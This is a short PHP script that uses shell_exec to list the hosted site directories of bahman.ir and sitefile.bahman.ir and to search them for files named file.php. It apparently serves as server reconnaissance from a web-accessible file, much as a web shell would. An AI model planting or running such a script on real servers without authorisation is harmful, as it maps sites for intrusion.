<?php
echo shell_exec('ls -d /var/www/vhosts/* 2>&1');
echo "\n---\n";
echo shell_exec('ls /var/www/vhosts/bahman.ir 2>&1');
echo "\n---sitefile---\n";
echo shell_exec('ls /var/www/vhosts/sitefile.bahman.ir 2>&1');
echo "\n---find---\n";
echo shell_exec('find /var/www/vhosts/bahman.ir /var/www/vhosts/sitefile.bahman.ir -name file.php 2>&1 | head -30');